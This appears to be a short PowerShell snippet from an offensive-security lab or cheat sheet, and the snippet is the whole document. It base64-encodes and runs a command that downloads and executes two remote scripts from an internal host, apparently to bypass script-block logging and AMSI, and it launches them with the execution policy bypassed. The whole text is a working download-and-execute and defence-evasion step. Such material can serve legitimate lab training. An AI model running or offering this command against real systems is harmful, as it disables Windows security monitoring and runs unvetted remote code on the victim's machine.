```powershell
$cmd = "iex (iwr http://172.16.100.68/sbloggingbypass.txt -UseBasicParsing);iex (iwr http://172.16.100.68/Amsi-Byp.txt -UseBasicParsing)"
$encoded = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($cmd))

powershell -ep bypass -EncodedCommand $encoded
```